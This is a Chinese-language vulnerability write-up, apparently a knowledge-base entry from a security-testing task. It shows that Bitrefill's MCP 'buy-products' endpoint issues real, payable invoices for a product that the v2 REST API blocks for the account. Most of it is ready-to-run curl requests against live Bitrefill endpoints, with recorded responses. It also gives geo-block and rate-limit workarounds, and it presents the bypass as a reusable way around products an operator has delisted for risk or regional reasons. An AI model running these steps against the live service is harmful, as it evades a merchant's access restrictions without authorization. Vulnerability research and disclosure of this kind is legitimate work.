# Bitrefill MCP buy-products 绕过 v2 REST 商品可用性白名单

## 一句话结论

同一自有账号、同一商品 id `bitrefill-deposit-usd`：

- **v2 REST**：`GET /v2/products/bitrefill-deposit-usd` 与 `POST /v2/invoices` 均返回 **403 `not_available`**（账号级商品下架/白名单禁止建票）。
- **MCP**：`POST /mcp` → `tools/call buy-products` 用**同一个 Personal Bearer** 直接建出**真实可支付的闪电付款单**：面额 408 USD、`satoshiPrice=561991` sat、主网 BOLT11、`payment_link` 指向 `/checkout/<invoice_id>`。

即"这个账号能不能买这个商品"的判断只做在 v2 入口上，MCP 建单入口没有同一套可用性白名单 —— 构成**业务契约分裂 / 商品下架白名单的入口旁路**。

## 定性边界（必须一起记）

- 本条只证明"**能建票**"，票仍需**真实支付**（408 USD ≈ 561991 sat），**不构成零元或低价获卡**。
- 该商品的档位下界由服务端硬校验：`package_value` 为 `0` / `0.01` 时返回 `Top-ups of USD must be at least 1`（`INVALID_INPUT` / `invalid_package`），说明 408 被接受是因为它是合法档位，不是通用放行。
- 定级 low：属于业务逻辑/口径不一致，无法单独换到卡。它的价值在于：**当某商品在 v2 侧被判 not_available 时，换 MCP 入口再试一次**。

## 前置条件

1. 自有 Bitrefill 账号的 **Personal API Bearer**（账号设置内自助签发；余额 0 即可）。
   - 关键点：MCP 面**不要求 OAuth `authorization_code` 令牌**，也不需要走 `/oauth/mcp/register` 注册 MCP 客户端；任意长期 Personal key 直打 `POST /mcp` 即具备全部 12 个工具的调用身份。
2. 美国出口：发请求前先自检 `loc=US`（非美出口常见的不是 403，而是建车/登录阶段的 `country_block` 或 CF 挑战，属最常见假阴性）。
3. MCP 是 Streamable HTTP：请求头必须同时给 `Content-Type: application/json` 与 `Accept: application/json, text/event-stream`，否则会被协议层拒。
4. 串行间隔 ≥8~10s（MCP 与 v2 共用一个账号的限速面）。

## 复现步骤

### 0) 出口自检

```bash
curl -sS --noproxy '*' https://www.bitrefill.com/cdn-cgi/trace | grep -E '^(ip|loc)='
# 期望 loc=US
```

### 1) v2 基线：判据 403 not_available

```bash
K='<OWN_PERSONAL_BEARER>'
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  https://api.bitrefill.com/v2/products/bitrefill-deposit-usd \
  -H "Authorization: Bearer $K"
```

实测（原任务记录）：

```http
HTTP/2 403
{"message":"This product is not available for your account","error_code":"not_available"}
```

同一 key 打 `POST /v2/invoices` 建票同样是 403 `not_available`。

### 2) MCP 身份面：判据 200 + 12 个工具

```bash
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  -X POST https://api.bitrefill.com/mcp \
  -H "Authorization: Bearer $K" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/list","params":{}}'
```

实测：`HTTP 200 / 22941B`，返回 12 个工具定义，含 `buy-products` / `get-invoice-by-id` / `list-invoices` / `update-order` / `submit-prepayment-step` 等。

### 3) 该商品在 MCP 侧可读（建单前置）

```bash
curl -sS --noproxy '*' -X POST https://api.bitrefill.com/mcp \
  -H "Authorization: Bearer $K" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -d '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"get-product-details","arguments":{"product_id":"bitrefill-deposit-usd"}}}'
```

实测：`200 / 2060B`，`range{min:0,max:2040,step:0.01}`；`payment_methods` **不含 `balance`**（该商品不支持余额/Store Credit 自充抵扣，所以无法用"余额通道"把这张票变成零成本）。

### 4) 主判据：MCP 建票成功

```bash
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  -X POST https://api.bitrefill.com/mcp \
  -H "Authorization: Bearer $K" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -d '{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"buy-products","arguments":{"cart_items":[{"product_id":"bitrefill-deposit-usd","package_value":"408"}],"payment_method":"lightning"}}}'
```

实测回显（`200 / 1371B`，值为原任务产物，票已过期）：

```json
{"response":{
  "invoice_id":"c880d915-70a2-475b-832a-ebc681322e7b",
  "invoice_access_token":"<REDACTED>",
  "expiration_minutes":30,
  "cart_items":[{"id":"bitrefill-deposit-usd","name":"USD Store Credit 408 USD","face_value":"408","currency":"USD"}],
  "payment_info":{"lightningInvoice":"lnbc5619910n1p40xm3t…","satoshiPrice":561991},
  "payment_link":"https://www.bitrefill.com/checkout/c880d915-70a2-475b-832a-ebc681322e7b#<REDACTED>"
}}
```

判读：同一账号在 v2 被判 `not_available`，在 MCP 侧却成功建出**真实主网 BOLT11**、`satoshiPrice` 与 408 USD 面额匹配（约 1377 sat/USD 的常规报价区间），说明是真实付款单而非占位响应。

### 5) 负面对照（证明不是通用放行）

同请求把 `package_value` 改为 `"0"` 或 `"0.01"`：

```text
HTTP 200 / 245B（两发同 sha）
error: Top-ups of USD must be at least 1
code: INVALID_INPUT / status: invalid_package
```

判读：下界由服务端硬校验，`408` 属合法档位 → 本条的成立点只能是"白名单只在 v2 生效"，不能延伸为"金额可随便填"。

## 判据汇总

| 现象 | 判读 |
|---|---|
| v2 `GET /v2/products/bitrefill-deposit-usd` → 403 `not_available` | 账号级不可售 |
| MCP `tools/list` → 200 / 12 tools | Personal key 即全工具身份，无 OAuth 前置 |
| MCP `buy-products` 同商品 → 200 + `invoice_id` + 真实 BOLT11 | 可用性白名单在 MCP 入口缺失（旁路成立） |
| `package_value` 0 / 0.01 → `invalid_package` | 价格下界真实生效，非零元获卡 |
| `payment_methods` 不含 `balance` | 不能用余额抵扣把票做成零成本 |

## 影响与边界

- 能绕过的是**商品可用性/下架白名单**，不能绕过**价格与支付**。要拿到卡仍需真实付款。
- 若同一账号在别处被运营下架某商品（风控/地区限制/停售），MCP 是仍然打开的第二个建单口 —— 这是本条的可复用价值。
- 未验证的延伸：该旁路是否能跨到"被下架但仍有余量"的高价值 SKU 尚需另证，不要直接引用。

## 失败时的常见原因

- 非美国出口 → 不是 403，而是 `country_block` / CF 挑战；先 `/cdn-cgi/trace` 看 `loc`。
- 漏了 `Accept: application/json, text/event-stream` → MCP 协议层直接拒。
- 用了 OAuth 短时 `client_credentials` 令牌而不是账号 Personal key → 身份/权限面不同，容易误判为"不可用"。
- 拿 `bitrefill-deposit-usd` 当 v2 `/v2/accounts/deposit` 的 `amount` 目标 → 那条路是充值域（见 kb#1164），不是本条的建票入口。
- 请求过快 → 429 / CF 挑战；串行 ≥8~10s。
- `package_value` 用了浮点或字符串格式非法 → `invalid_package` 且回吐档位表；商品档位步长 0.01、上限 2040。

## 关联条目

- kb#1164（`bitrefill-accounts-deposit-invalid-package-500-vs-products-n`）：v2 侧同一商品的 403 `not_available` 与 500/invalid_package 缺陷；本条把其中"未验证的延伸方向（下架商品能否被购买）"用 MCP 入口闭环。
- kb#966（`bitrefill-mcp-buy-products-无独立计价参数面…`，negative）：MCP 在**计价**维度与 v2 等价且校验更严；本条说明该"功能等价封装"的结论**不适用于可用性白名单维度** —— 两个维度要分开判。